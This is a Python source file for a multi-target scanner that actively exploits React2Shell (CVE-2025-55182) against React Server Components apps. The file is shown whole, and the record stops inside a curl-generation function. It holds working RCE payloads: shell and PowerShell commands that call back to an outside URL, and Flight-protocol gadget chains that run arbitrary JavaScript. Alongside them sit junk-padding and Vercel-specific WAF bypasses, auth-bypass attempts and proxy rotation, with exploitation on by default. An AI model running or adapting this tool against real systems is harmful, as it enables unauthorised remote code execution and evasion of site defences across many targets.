#!/usr/bin/env python3
"""
React2Shell (CVE-2025-55182) Multi-Target Scanner with Proxy Support
Includes WAF detection, Flight protocol checks, Active RCE payload testing
Supports Webshare.io proxy rotation with health checks

Version: v2.26.0
Updated: December 2025

v2.26.0 Changes:
- Enhanced WAF fingerprinting: Detects 10+ WAF types (Cloudflare, Akamai, AWS WAF, Google Cloud Armor, Sucuri, Fastly, Imperva, Barracuda, F5 BIG-IP, FortiWeb, ModSecurity, Citrix NetScaler)
- Cloud provider fingerprinting: Detects AWS, Google Cloud, Azure, and 15+ other cloud providers (DigitalOcean, Oracle, IBM, Alibaba, Tencent, Vultr, Linode, Hetzner, OVH, Scaleway, Cloudflare, Vercel, Netlify, Render, Railway)
- WAF bypass block tracking: Counts how many times WAF bypass attempts were blocked
- Auth bypass block tracking: Counts how many times auth bypass attempts were blocked
- Comprehensive statistics: Bypass statistics and fingerprinting data in scan summaries and reports
- Enhanced JSON results: Added fingerprinting_summary field for easy per-URL querying (WAF, cloud provider, OS, blocked status)

v2.25.0 Changes:
- OS fingerprinting enhancements: Extracts OS version information (Windows Server versions, Ubuntu/Debian/CentOS versions)
- OS counting: Displays count of detected OS types (Windows, Linux, Unknown) in scan summary
- NVD OS vulnerability search: Automatically queries NVD for OS-specific CVEs based on detected OS and versions
- Enhanced CVE correlation: Includes OS statistics and OS-specific vulnerabilities in enriched reports

v2.24.0 Changes:
- Proxy IP tracking: Captures exit node IP used for each vulnerability detection
- Enhanced reproduction steps: Added manual verification process for bug bounty programs

v2.23.0 Changes:
- Enhanced logging: Shows NVD API key (masked) and Callback URL at scan start
- Detailed scan activity logging: Displays when auth-bypass, payload execution, or callbacks are being used
- Improved visibility: Scan messages now indicate specific actions (payload testing, auth-bypass, indicator-only)

v2.22 Changes:
- Version bump to align with scanner suite

v2.19 Changes (AGGRESSIVE MODE BY DEFAULT):
- NEW: Active RCE payload testing with OS fingerprinting (enabled by default)
- NEW: Multiple payload variants (Assetnote math calc, lachlan2k POCs, PowerShell)
- NEW: Auto-detect Windows/Linux and use appropriate payloads
- NEW: WAF bypass with junk data prepending (128KB default)
- NEW: Stop-on-RCE - scanning stops immediately when RCE confirmed
- NEW: Callback verification support (--callback or CALLBACK_URL env var)
- NEW: CVE correlation now ON by default (use --no-cve-correlation to disable)
- NEW: --safe-mode for indicator-only scanning (no active exploitation)
- Use --no-payload-test to disable active RCE testing
- Use --no-waf-bypass to disable WAF bypass attempts

v2.18 Changes:
- Auth bypass scanning for RSC endpoints (enabled by default)
- Auto-tries 50+ bypass techniques when encountering 400/401/403 on RSC endpoints
- Path manipulation, header injection, method variation bypasses
- Use --no-auth-bypass to disable auth bypass scanning

v2.17 Changes:
- Added internal domain pre-filtering (skips .test., .internal., .corp., .local.)
- Added response caching to reduce bandwidth (package.json, manifests)
- Smart retry logic: fast-fail on SSL errors for internal domains
- CVE correlation integration (--correlate-cves flag)
- Dead host detection: skip immediately on connection refused
- Environment variable support for NVD_API_KEY
- Bandwidth optimization: ~30% reduction on typical scans

v2.16 Changes:
- Added --log-file option to capture all console output to file for auditing
- Added --ca-cert option for custom CA certificate bundles (corporate/internal domains)
- Enhanced SSL error handling with specific guidance for common errors:
  - WRONG_VERSION_NUMBER: Suggests VPN/internal access or HTTP on HTTPS port
  - CERTIFICATE_VERIFY_FAILED: Points to --ca-cert option
  - TLSV1_ALERT_INTERNAL_ERROR: Indicates client certificate may be required
- Log files strip ANSI color codes for clean text output
- Session headers/footers in log files with timestamps

v2.15 Changes:
- Server Reference Manifest analysis (exposes callable server functions)
- Client/Server boundary violation detection (missing "use client" directives)
- Dynamic server function detection (dynamicFn, eval, Function with server code)
- Error message disclosure testing (malformed payloads to leak version info)
- Webpack module boundary analysis (module IDs, server:: function refs)
- Next.js route handler detection (/api/rsc, /api/invoke, webhooks)
- Client-side RSC call detection (unsafe fetch patterns)
- Source map exposure analysis (.js.map files)
- Build forensics extraction (timestamps, hashes)
- Experimental features detection (experimental.serverActions)
- Indirect RSC invocation detection (tRPC, GraphQL, webhooks)
- Updated confidence scoring with 11 new factors

v2.14 Changes:
- Enhanced vulnerability detection with confidence scoring system (0-100)
- Expanded RSC endpoint discovery (15+ endpoints)
- Added Server Action detection ("use server", formAction, x-action)
- Package.json and build artifact version extraction
- Improved React Flight response fingerprinting with specific patterns
- Streaming pattern detection (text/x-component, chunked encoding)
- Deeper JS bundle analysis (buildManifest, webpack chunks)
- Active probe for vulnerability confirmation
- WAF bypass opportunity monitoring
- Fixed false positive filtering (requires stronger evidence)
- Respects Retry-After headers for rate limiting
- Thread-safe proxy rotation with proper locking
- Fixed bare exception handling

v2.13 Changes:
- Added subdomain scanning depth control (-d/--depth parameter)
- Supports depth levels 1-5 (1 = x.example.com, 2 = x.y.example.com, etc.)
- Uses subfinder -recursive -max-depth for deeper enumeration
- Updated fast_scan.sh and scan_program.sh with depth parameter

v2.12 Changes:
- Increased default timeout to 15 seconds (from 10) for better proxy compatibility
- Added comprehensive timeout troubleshooting documentation
- Enhanced troubleshooting section with sudo/PROXY and timeout guidance
- Updated scan_program.sh to use 15-second timeout by default

v2.11 Changes:
- Enhanced framework detection: Added React Router RSC, Vite RSC plugin, Parcel RSC plugin, RedwoodSDK, Waku
- Added detection for react-server-dom-parcel and react-server-dom-turbopack (in addition to webpack)
- Framework-specific detection in JS bundle analysis
- Updated jq filter to catch all vulnerable RSC frameworks

v2.10 Changes:
- Added scan_analysis field showing what was checked
- Added assessment_reason field explaining vulnerability determination
- Enhanced summary output with detailed NOT VULNERABLE analysis
- JS bundle analysis count tracking
"""

import requests
import re
import json
import argparse
import concurrent.futures
from datetime import datetime
from urllib.parse import urljoin, urlparse
import warnings
import time
import random
import threading
from collections import deque
import queue
import sys
import os
import ssl
import secrets
import string
import socket

# Only suppress specific SSL warnings when explicitly requested
# warnings.filterwarnings('ignore', message='Unverified HTTPS request')


class LogWriter:
    """Tee-style writer that outputs to both console and log file"""
    def __init__(self, log_file=None):
        self.terminal = sys.stdout
        self.log_file = None
        if log_file:
            self.log_file = open(log_file, 'a', encoding='utf-8')
            # Write session header
            self.log_file.write(f"\n{'='*60}\n")
            self.log_file.write(f"React2Shell Scanner Session - {datetime.now().isoformat()}\n")
            self.log_file.write(f"{'='*60}\n\n")
            self.log_file.flush()

    def write(self, message):
        self.terminal.write(message)
        if self.log_file:
            # Strip ANSI color codes for log file
            clean_message = re.sub(r'\033\[[0-9;]*m', '', message)
            self.log_file.write(clean_message)
            self.log_file.flush()

    def flush(self):
        self.terminal.flush()
        if self.log_file:
            self.log_file.flush()

    def close(self):
        if self.log_file:
            self.log_file.write(f"\n{'='*60}\n")
            self.log_file.write(f"Session ended - {datetime.now().isoformat()}\n")
            self.log_file.write(f"{'='*60}\n")
            self.log_file.close()


def get_public_ip(proxies=None, timeout=5):
    """Get public IP address (through proxy if configured)"""
    try:
        response = requests.get('https://api.ipify.org?format=json', timeout=timeout, proxies=proxies, verify=False)
        return response.json().get('ip', 'unknown')
    except (requests.RequestException, ValueError, KeyError):
        return 'unknown'


def get_local_ip():
    """Get local IP address"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return 'unknown'


# Internal domain patterns to skip (saves bandwidth on unreachable hosts)
INTERNAL_DOMAIN_PATTERNS = [
    r'\.test\.',           # .test.company.com
    r'\.internal\.',       # .internal.company.com
    r'\.corp\.',           # .corp.company.com
    r'\.local\.',          # .local.company.com
    r'\.dev\.',            # .dev.company.com (often internal)
    r'\.staging\.',        # .staging.company.com
    r'\.stage\.',          # .stage.company.com
    r'\.uat\.',            # .uat.company.com
    r'\.qa\.',             # .qa.company.com
    r'\.preprod\.',        # .preprod.company.com
    r'-test\.',            # app-test.company.com
    r'-dev\.',             # app-dev.company.com
    r'-staging\.',         # app-staging.company.com
    r'-internal\.',        # app-internal.company.com
    r'\.localhost',        # anything.localhost
    r'\.localdomain',      # anything.localdomain
]


class ResponseCache:
    """Cache for HTTP responses to reduce bandwidth"""

    def __init__(self, max_size: int = 1000):
        self.cache = {}
        self.max_size = max_size
        self._lock = threading.Lock()

    def get(self, url: str) -> dict:
        """Get cached response if available"""
        with self._lock:
            return self.cache.get(url)

    def set(self, url: str, data: dict):
        """Cache a response"""
        with self._lock:
            # Simple LRU: remove oldest if at capacity
            if len(self.cache) >= self.max_size:
                oldest_key = next(iter(self.cache))
                del self.cache[oldest_key]
            self.cache[url] = data

    def has(self, url: str) -> bool:
        """Check if URL is cached"""
        with self._lock:
            return url in self.cache

    def clear(self):
        """Clear all cached responses"""
        with self._lock:
            self.cache.clear()


class DeadHostTracker:
    """Track dead hosts to avoid repeated connection attempts"""

    def __init__(self):
        self.dead_hosts = set()
        self.internal_hosts = set()
        self.proxy_blocked_hosts = {}  # host -> reason mapping for proxy-level blocks
        self.app_blocked_hosts = {}    # host -> status_code for application-level 403s
        self._lock = threading.Lock()

    def is_dead(self, host: str) -> bool:
        """Check if host is marked as dead"""
        with self._lock:
            return host in self.dead_hosts

    def mark_dead(self, host: str, reason: str = ""):
        """Mark a host as dead"""
        with self._lock:
            self.dead_hosts.add(host)

    def is_internal(self, host: str) -> bool:
        """Check if host matches internal domain patterns"""
        with self._lock:
            if host in self.internal_hosts:
                return True

        # Check against patterns
        for pattern in INTERNAL_DOMAIN_PATTERNS:
            if re.search(pattern, host, re.IGNORECASE):
                with self._lock:
                    self.internal_hosts.add(host)
                return True
        return False

    def mark_proxy_blocked(self, host: str, reason: str = "client_connect_forbidden_host"):
        """Mark a host as blocked at proxy level (Webshare/proxy service block)"""
        with self._lock:
            self.proxy_blocked_hosts[host] = reason
            self.dead_hosts.add(host)  # Also mark as dead to skip future requests

    def mark_app_blocked(self, host: str, status_code: int = 403):
        """Mark a host as blocked at application level (target returns 401/403)"""
        with self._lock:
            self.app_blocked_hosts[host] = status_code

    def is_proxy_blocked(self, host: str) -> bool:
        """Check if host is blocked at proxy level"""
        with self._lock:
            return host in self.proxy_blocked_hosts

    def get_stats(self) -> dict:
        """Get tracking statistics"""
        with self._lock:
            return {
                'dead_hosts': len(self.dead_hosts),
                'internal_hosts': len(self.internal_hosts),
                'proxy_blocked_hosts': len(self.proxy_blocked_hosts),
                'app_blocked_hosts': len(self.app_blocked_hosts)
            }

    def get_proxy_blocked_summary(self) -> dict:
        """Get summary of proxy-blocked hosts with reasons"""
        with self._lock:
            return dict(self.proxy_blocked_hosts)

    def get_app_blocked_summary(self) -> dict:
        """Get summary of application-blocked hosts"""
        with self._lock:
            return dict(self.app_blocked_hosts)


class PayloadTester:
    """
    Active RCE payload testing with OS fingerprinting and multiple payload variants.

    v2.19 - Integrates techniques from:
    - Assetnote react2shell-scanner (41*271=11111 math payload)
    - lachlan2k POC variants (Webpack gadget chains)
    - WAF bypass with junk data prepending
    - Callback verification for definitive RCE proof
    """

    # Deterministic math for RCE verification
    MATH_A = 41
    MATH_B = 271
    EXPECTED_RESULT = 11111  # 41 * 271

    # WAF bypass junk data size (bytes)
    DEFAULT_WAF_JUNK_SIZE = 128 * 1024  # 128KB

    def __init__(self, callback_url=None, waf_junk_size=None, timeout=15, researcher=None):
        """
        Initialize payload tester.

        Args:
            callback_url: Webhook URL for RCE verification (or CALLBACK_URL env var)
            waf_junk_size: Size of junk data for WAF bypass (default: 128KB)
            timeout: Request timeout in seconds
            researcher: Bug bounty handle for X-Bug-Bounty-Handle header
        """
        # Check environment variable first, then argument
        self.callback_url = callback_url or os.environ.get('CALLBACK_URL')
        self.waf_junk_size = waf_junk_size or self.DEFAULT_WAF_JUNK_SIZE
        self.timeout = timeout
        self.researcher = researcher
        self._lock = threading.Lock()

        # Stats
        self.rce_confirmed_count = 0
        self.os_fingerprints = {}  # host -> OS info
        self.successful_payloads = {}  # host -> payload info

    def fingerprint_os(self, url, response=None, headers=None):
        """
        Fingerprint the target OS based on response characteristics.

        Returns dict with:
            - os: 'windows', 'linux', 'unknown'
            - confidence: 'high', 'medium', 'low'
            - indicators: list of detection indicators
            - version: OS version if detected (e.g., 'Windows Server 2019', 'Ubuntu 20.04')
            - version_info: Additional version details
        """
        parsed = urlparse(url)
        host = parsed.netloc

        indicators = []
        os_type = 'unknown'
        confidence = 'low'
        os_version = None
        version_info = {}

        if headers is None and response is not None:
            headers = dict(response.headers)

        if headers:
            headers_lower = {k.lower(): v.lower() for k, v in headers.items()}
            server = headers_lower.get('server', '')
            server_original = headers.get('Server', headers.get('server', ''))

            # Windows indicators
            windows_indicators = [
                ('iis' in server, 'IIS server detected'),
                ('microsoft' in server, 'Microsoft server'),
                ('asp.net' in headers_lower.get('x-aspnet-version', ''), 'ASP.NET version header'),
                ('asp.net' in headers_lower.get('x-powered-by', ''), 'ASP.NET powered-by'),
                ('.aspx' in url.lower(), 'ASPX extension in URL'),
                ('windows' in server, 'Windows in server header'),
            ]

            # Linux indicators
            linux_indicators = [
                ('nginx' in server, 'nginx server detected'),
                ('apache' in server, 'Apache server detected'),
                ('ubuntu' in server, 'Ubuntu in server'),
                ('debian' in server, 'Debian in server'),
                ('centos' in server, 'CentOS in server'),
                ('unix' in server.lower(), 'Unix in server'),
                ('linux' in server.lower(), 'Linux in server'),
            ]

            windows_score = sum(1 for match, desc in windows_indicators if match)
            linux_score = sum(1 for match, desc in linux_indicators if match)

            # Extract version information
            import re
            
            # Windows version extraction
            if windows_score > 0:
                # IIS version patterns: "Microsoft-IIS/10.0", "IIS/8.5"
                iis_match = re.search(r'IIS[/\s]+(\d+\.\d+)', server_original, re.IGNORECASE)
                if iis_match:
                    iis_version = iis_match.group(1)
                    version_info['iis_version'] = iis_version
                    # Map IIS versions to Windows Server versions
                    iis_to_windows = {
                        '10.0': 'Windows Server 2016/2019',
                        '8.5': 'Windows Server 2012 R2',
                        '8.0': 'Windows Server 2012',
                        '7.5': 'Windows Server 2008 R2',
                        '7.0': 'Windows Server 2008'
                    }
                    if iis_version in iis_to_windows:
                        os_version = iis_to_windows[iis_version]
                
                # Windows Server version in server header
                win_match = re.search(r'Windows\s+Server\s+(\d{4})', server_original, re.IGNORECASE)
                if win_match:
                    os_version = f"Windows Server {win_match.group(1)}"
            
            # Linux version extraction
            if linux_score > 0:
                # Ubuntu version: "Ubuntu" or "Ubuntu/20.04"
                ubuntu_match = re.search(r'Ubuntu[/\s]+(\d+\.\d+)', server_original, re.IGNORECASE)
                if ubuntu_match:
                    os_version = f"Ubuntu {ubuntu_match.group(1)}"
                    version_info['ubuntu_version'] = ubuntu_match.group(1)
                
                # Debian version
                debian_match = re.search(r'Debian[/\s]+(\d+)', server_original, re.IGNORECASE)
                if debian_match:
                    os_version = f"Debian {debian_match.group(1)}"
                    version_info['debian_version'] = debian_match.group(1)
                
                # CentOS version
                centos_match = re.search(r'CentOS[/\s]+(\d+)', server_original, re.IGNORECASE)
                if centos_match:
                    os_version = f"CentOS {centos_match.group(1)}"
                    version_info['centos_version'] = centos_match.group(1)
                
                # Generic Linux kernel version (if present)
                kernel_match = re.search(r'Linux[/\s]+(\d+\.\d+\.\d+)', server_original, re.IGNORECASE)
                if kernel_match:
                    version_info['kernel_version'] = kernel_match.group(1)

            # Collect matched indicators
            for match, desc in windows_indicators:
                if match:
                    indicators.append(f"Windows: {desc}")
            for match, desc in linux_indicators:
                if match:
                    indicators.append(f"Linux: {desc}")

            # Determine OS
            if windows_score > linux_score and windows_score >= 1:
                os_type = 'windows'
                confidence = 'high' if windows_score >= 2 else 'medium'
            elif linux_score > windows_score and linux_score >= 1:
                os_type = 'linux'
                confidence = 'high' if linux_score >= 2 else 'medium'
            elif linux_score == 0 and windows_score == 0:
                # Default to linux (most common for Next.js/React apps)
                os_type = 'linux'
                confidence = 'low'
                indicators.append('Default: Assuming Linux (common for Node.js)')

        result = {
            'os': os_type,
            'confidence': confidence,
            'indicators': indicators,
            'version': os_version,
            'version_info': version_info
        }

        # Cache result
        with self._lock:
            self.os_fingerprints[host] = result

        return result

    def generate_junk_data(self, size=None):
        """Generate random junk data for WAF bypass"""
        size = size or self.waf_junk_size
        # Use random printable ASCII characters
        import string
        chars = string.ascii_letters + string.digits
        return ''.join(random.choice(chars) for _ in range(size))

    def build_rce_payload_unix(self, callback_url=None):
        """
        Build Unix shell RCE payload using the Assetnote math calculation technique.
        Payload executes: echo $((41*271)) which outputs 11111
        """
        callback = callback_url or self.callback_url

        # Build the shell command
        if callback:
            # Include callback for verification
            cmd = f'sh -c "result=$((41*271)); curl -s {callback}?r=$result"'
        else:
            # Just the math calculation
            cmd = 'sh -c "echo $((41*271))"'

        return self._build_multipart_payload(cmd)

    def build_rce_payload_windows(self, callback_url=None):
        """
        Build Windows PowerShell RCE payload.
        Payload executes: [int](41*271) which outputs 11111
        """
        callback = callback_url or self.callback_url

        # Build the PowerShell command
        if callback:
            # Include callback for verification
            cmd = f'powershell -c "$r=41*271; Invoke-WebRequest -Uri \'{callback}?r=$r\' -UseBasicParsing"'
        else:
            # Just the math calculation
            cmd = 'powershell -c "41*271"'

        return self._build_multipart_payload(cmd)

    def build_rce_payload_lachlan_simple(self, callback_url=None):
        """
        Build payload based on lachlan2k's submitted POC (01-submitted-poc.js).
        Uses the $@x chunk reference technique with _formData gadget.
        """
        callback = callback_url or self.callback_url

        # The code to execute - using console.log for safe verification
        if callback:
            code = f'fetch("{callback}?poc=lachlan_simple&r=" + (41*271))'
        else:
            code = 'console.log(41*271)'

        # Build the serialized payload structure based on POC analysis
        payload_obj = {
            '0': '$1',
            '1': {
                'status': 'resolved_model',
                '_response': '$@4',
                'value': {'then': '$@2'},
                'then': '$@2'
            },
            '2': '$@3',
            '3': [],
            '4': {
                '_prefix': f'{code}//',
                '_formData': '$@5',
                '_chunks': '$@6'
            },
            '5': {'constructor': {'constructor': '$@7'}},
            '6': [],
            '7': 'Function'
        }

        return self._build_flight_payload(payload_obj)

    def build_rce_payload_webpack(self, callback_url=None):
        """
        Build payload based on lachlan2k's first POC (00-very-first-rce-poc).
        Targets Webpack-based Next.js builds specifically.
        """
        callback = callback_url or self.callback_url

        if callback:
            code = f'(async()=>{{await fetch("{callback}?poc=webpack&r="+(41*271))}})();'
        else:
            code = '(()=>console.log(41*271))();'

        # Webpack-specific payload structure
        payload_obj = {
            '0': '$1',
            '1': {
                'id': '__webpack_require__',
                'chunks': '$@2',
                'name': code
            },
            '2': [[0], {'0': '$@3'}],
            '3': {
                'exports': {},
                'id': 0,
                'loaded': True
            }
        }

        return self._build_flight_payload(payload_obj)

    def _build_multipart_payload(self, command):
        """
        Build multipart form data payload for RCE.
        Based on Assetnote scanner technique.
        """
        import io

        boundary = '----WebKitFormBoundary' + secrets.token_hex(8)

        # Build multipart body
        body_parts = []

        # Action ID field
        body_parts.append(f'--{boundary}')
        body_parts.append('Content-Disposition: form-data; name="1_$ACTION_ID"')
        body_parts.append('')
        body_parts.append(command)

        # Close boundary
        body_parts.append(f'--{boundary}--')

        body = '\r\n'.join(body_parts)

        return {
            'body': body,
            'content_type': f'multipart/form-data; boundary={boundary}',
            'boundary': boundary
        }

    def _build_flight_payload(self, payload_obj):
        """
        Build React Flight protocol payload.
        """
        # Serialize to Flight format
        flight_data = json.dumps(payload_obj)

        return {
            'body': flight_data,
            'content_type': 'text/x-component',
            'format': 'flight'
        }

    def build_waf_bypass_payload(self, base_payload, junk_size=None):
        """
        Wrap payload with junk data for WAF bypass.
        Prepends random data to exceed WAF inspection limits.
        """
        junk = self.generate_junk_data(junk_size)

        if isinstance(base_payload, dict):
            # For multipart payloads, prepend junk to body
            return {
                'body': junk + base_payload['body'],
                'content_type': base_payload.get('content_type', 'text/x-component'),
                'waf_bypass': True,
                'junk_size': len(junk)
            }
        else:
            return junk + str(base_payload)

    def build_vercel_bypass_payload(self, command):
        """
        Build Vercel-specific WAF bypass payload.
        Uses alternative multipart structure that bypasses Vercel's WAF.
        """
        boundary = '----VercelBypass' + secrets.token_hex(8)

        # Vercel-specific multipart structure
        body_parts = []
        body_parts.append(f'--{boundary}')
        body_parts.append('Content-Disposition: form-data; name="0"')
        body_parts.append('Content-Type: text/plain;charset=UTF-8')
        body_parts.append('')
        body_parts.append('["$K1"]')
        body_parts.append(f'--{boundary}')
        body_parts.append('Content-Disposition: form-data; name="1_$ACTION_ID"')
        body_parts.append('')
        body_parts.append(command)
        body_parts.append(f'--{boundary}--')

        body = '\r\n'.join(body_parts)

        return {
            'body': body,
            'content_type': f'multipart/form-data; boundary={boundary}',
            'vercel_bypass': True
        }

    def _get_proxy_ip(self, proxies=None):
        """Get the actual proxy IP (exit node) that was used for the request"""
        if not proxies:
            return None
        try:
            # Use the same proxy to get the exit node IP
            response = requests.get(
                'https://api.ipify.org?format=json',
                proxies=proxies,
                timeout=5,
                verify=False
            )
            if response.status_code == 200:
                return response.json().get('ip', None)
        except Exception:
            # If we can't get the IP, that's okay - just return None
            pass
        return None

    def check_rce_response(self, response, payload_type='math'):
        """
        Check if response indicates successful RCE.

        Returns dict with:
            - confirmed: bool
            - method: detection method used
            - evidence: evidence of RCE
        """
        result = {
            'confirmed': False,
            'method': None,
            'evidence': None
        }

        if response is None:
            return result

        # Method 1: Check X-Action-Redirect header (Assetnote technique)
        redirect_header = response.headers.get('X-Action-Redirect', '')
        if f'a={self.EXPECTED_RESULT}' in redirect_header or f'={self.EXPECTED_RESULT}' in redirect_header:
            result['confirmed'] = True
            result['method'] = 'x-action-redirect'
            result['evidence'] = f'X-Action-Redirect header contains {self.EXPECTED_RESULT}'
            return result

        # Method 2: Check response body for math result
        try:
            body = response.text
            # Look for the expected result in various contexts
            patterns = [
                str(self.EXPECTED_RESULT),  # Raw number
                f'"{self.EXPECTED_RESULT}"',  # JSON string
                f'result={self.EXPECTED_RESULT}',  # Query param style
                f'r={self.EXPECTED_RESULT}',  # Short param
            ]

            for pattern in patterns:
                if pattern in body:
                    # Avoid false positives - check it's not just in our request echoed back
                    if '41*271' not in body and '41 * 271' not in body:
                        result['confirmed'] = True
                        result['method'] = 'response_body'
                        result['evidence'] = f'Response contains calculated result: {self.EXPECTED_RESULT}'
                        return result
        except Exception:
            pass

        # Method 3: Check for side-channel indicators (safe check mode)
        if response.status_code == 500:
            # Check for specific error digests that indicate payload parsing
            error_indicators = [
                'Cannot read properties of undefined',
                'is not a function',
                'Unexpected token',
                'SyntaxError',
            ]
            try:
                body = response.text.lower()
                for indicator in error_indicators:
                    if indicator.lower() in body:
                        result['method'] = 'side_channel'
                        result['evidence'] = f'Error indicates payload parsing: {indicator}'
                        # Not confirmed, but worth investigating
                        result['requires_callback'] = True
                        return result
            except Exception:
                pass

        return result

    def test_rce(self, url, proxies=None, verify_ssl=False, os_type=None, headers=None):
        """
        Test target for RCE vulnerability with multiple payload variants.

        Args:
            url: Target URL
            proxies: Proxy configuration
            verify_ssl: SSL verification setting
            os_type: Target OS ('windows', 'linux', or None for auto-detect)
            headers: Additional headers

        Returns dict with:
            - rce_confirmed: bool
            - payload_used: name of successful payload
            - os_detected: detected OS
            - callback_sent: whether callback was sent
            - response_evidence: evidence from response
            - all_attempts: list of all test results
            - request_details: full request details for reproduction
            - curl_command: ready-to-use curl command
        """
        result = {
            'rce_confirmed': False,
            'payload_used': None,
            'os_detected': None,
            'callback_sent': bool(self.callback_url),
            'callback_url': self.callback_url,
            'response_evidence': None,
            'all_attempts': [],
            'waf_bypass_used': False,
            'request_details': None,
            'curl_command': None,
            'reproduction_steps': None
        }

        # Determine target endpoints
        parsed = urlparse(url)
        base_url = f"{parsed.scheme}://{parsed.netloc}"

        endpoints = [
            '/',  # Root path
            '/_next/rsc',  # Next.js RSC endpoint
            '/api/__nextjs_action',  # Next.js action endpoint
            '/RSC/foo.txt',  # Waku endpoint
        ]

        # Build payload list based on OS
        if os_type is None:
            # Try to fingerprint first
            try:
                fp_response = requests.get(url, timeout=self.timeout, verify=verify_ssl, proxies=proxies)
                os_info = self.fingerprint_os(url, response=fp_response)
                os_type = os_info['os']
                result['os_detected'] = os_info
            except Exception:
                os_type = 'linux'  # Default
                result['os_detected'] = {'os': 'linux', 'confidence': 'low', 'indicators': ['Default assumption']}

        # Build payloads based on OS
        payloads = []

        if os_type == 'windows':
            payloads.append(('windows_powershell', self.build_rce_payload_windows()))
            payloads.append(('unix_shell', self.build_rce_payload_unix()))  # Try both
        else:
            payloads.append(('unix_shell', self.build_rce_payload_unix()))
            payloads.append(('windows_powershell', self.build_rce_payload_windows()))  # Try both

        # Add Flight protocol payloads
        payloads.append(('lachlan_simple', self.build_rce_payload_lachlan_simple()))
        payloads.append(('webpack_gadget', self.build_rce_payload_webpack()))

        # Test each endpoint with each payload
        for endpoint in endpoints:
            test_url = base_url + endpoint

            for payload_name, payload_data in payloads:
                attempt = {
                    'endpoint': endpoint,
                    'payload': payload_name,
                    'status': None,
                    'rce_check': None,
                    'waf_bypass': False
                }

                try:
                    # Prepare headers
                    req_headers = {
                        'Content-Type': payload_data.get('content_type', 'text/x-component'),
                        'Next-Action': 'x',
                        'Accept': '*/*',
                    }
                    # Add researcher handle if provided
                    if self.researcher:
                        req_headers['X-Bug-Bounty-Handle'] = self.researcher
                    if headers:
                        req_headers.update(headers)

                    # Log payload execution
                    callback_note = f" (callback: {self.callback_url})" if self.callback_url else ""
                    print(f"[{datetime.now().strftime('%H:%M:%S')}] [INFO] Executing payload '{payload_name}' on {test_url}{callback_note}")

                    # Send payload
                    response = requests.post(
                        test_url,
                        data=payload_data['body'],
                        headers=req_headers,
                        timeout=self.timeout,
                        verify=verify_ssl,
                        proxies=proxies,
                        allow_redirects=False
                    )

                    attempt['status'] = response.status_code

                    # Check for RCE
                    rce_check = self.check_rce_response(response)
                    attempt['rce_check'] = rce_check

                    if rce_check['confirmed']:
                        result['rce_confirmed'] = True
                        result['payload_used'] = payload_name
                        result['response_evidence'] = rce_check
                        result['successful_endpoint'] = endpoint
                        result['all_attempts'].append(attempt)

                        # Get proxy IP (exit node) that was used for this request
                        proxy_ip = self._get_proxy_ip(proxies)

                        # Capture full request details for reproduction
                        result['request_details'] = {
                            'method': 'POST',
                            'url': test_url,
                            'headers': req_headers,
                            'body': payload_data['body'],
                            'content_type': payload_data.get('content_type'),
                            'response_status': response.status_code,
                            'response_headers': dict(response.headers),
                            'proxy_ip': proxy_ip,  # Capture the proxy IP used
                        }

                        # Generate curl command for reproduction
                        result['curl_command'] = self._generate_curl_command(
                            test_url, req_headers, payload_data['body']
                        )

                        # Generate reproduction steps
                        result['reproduction_steps'] = self._generate_reproduction_steps(
                            test_url, req_headers, payload_data, payload_name,
                            response, rce_check, self.callback_url, waf_bypass=False
                        )

                        # Track success
                        with self._lock:
                            self.rce_confirmed_count += 1
                            self.successful_payloads[parsed.netloc] = {
                                'payload': payload_name,
                                'endpoint': endpoint,
                                'evidence': rce_check,
                                'curl_command': result['curl_command']
                            }

                        return result

                    # If blocked by WAF, try WAF bypass
                    if response.status_code == 403:
                        print(f"[{datetime.now().strftime('%H:%M:%S')}] [INFO] WAF bypass: {test_url} - payload blocked (403), trying with junk data prepend...")
                        # Try with junk data
                        bypass_payload = self.build_waf_bypass_payload(payload_data)
                        bypass_response = requests.post(
                            test_url,
                            data=bypass_payload['body'],
                            headers=req_headers,
                            timeout=self.timeout,
                            verify=verify_ssl,
                            proxies=proxies,
                            allow_redirects=False
                        )

                        bypass_check = self.check_rce_response(bypass_response)
                        attempt['waf_bypass'] = True
                        attempt['bypass_status'] = bypass_response.status_code
                        attempt['bypass_rce_check'] = bypass_check

                        # Track WAF bypass block if still 403 after bypass attempt
                        if bypass_response.status_code == 403 and not bypass_check['confirmed']:
                            # WAF bypass was attempted but still blocked
                            # Note: We'll track this in the scanner, not here in PayloadTester
                            # The scanner will check for this condition
                            pass

                        if bypass_check['confirmed']:
                            result['rce_confirmed'] = True
                            result['payload_used'] = f"{payload_name}_waf_bypass"
                            result['response_evidence'] = bypass_check
                            result['waf_bypass_used'] = True
                            result['successful_endpoint'] = endpoint
                            result['all_attempts'].append(attempt)

                            # Get proxy IP (exit node) that was used for this request
                            proxy_ip = self._get_proxy_ip(proxies)

                            # Capture full request details for reproduction (with WAF bypass)
                            result['request_details'] = {
                                'method': 'POST',
                                'url': test_url,
                                'headers': req_headers,
                                'body': bypass_payload['body'],
                                'content_type': bypass_payload.get('content_type'),
                                'response_status': bypass_response.status_code,
                                'response_headers': dict(bypass_response.headers),
                                'waf_bypass': True,
                                'junk_size_bytes': bypass_payload.get('junk_size', self.waf_junk_size),
                                'proxy_ip': proxy_ip,  # Capture the proxy IP used
                            }

                            # Generate curl command for reproduction
                            result['curl_command'] = self._generate_curl_command(
                                test_url, req_headers, bypass_payload['body'], waf_bypass=True
                            )

                            # Generate reproduction steps
                            result['reproduction_steps'] = self._generate_reproduction_steps(
                                test_url, req_headers, bypass_payload, f"{payload_name}_waf_bypass",
                                bypass_response, bypass_check, self.callback_url, waf_bypass=True
                            )

                            with self._lock:
                                self.rce_confirmed_count += 1
                                self.successful_payloads[parsed.netloc] = {
                                    'payload': f"{payload_name}_waf_bypass",
                                    'endpoint': endpoint,
                                    'evidence': bypass_check,
                                    'waf_bypass': True,
                                    'curl_command': result['curl_command']
                                }

                            return result

                except requests.exceptions.RequestException as e:
                    attempt['error'] = str(e)[:100]
                except Exception as e:
                    attempt['error'] = str(e)[:100]

                result['all_attempts'].append(attempt)

        return result

    def get_stats(self):
        """Get payload testing statistics"""
        with self._lock:
            return {
                'rce_confirmed_count': self.rce_confirmed_count,
                'os_fingerprints': len(self.os_fingerprints),
                'successful_payloads': dict(self.successful_payloads)
            }

    def _generate_curl_command(self, url, headers, body, waf_bypass=False):
        """Generate a curl command for reproducing the request"""
        # Escape single quotes in body for shell
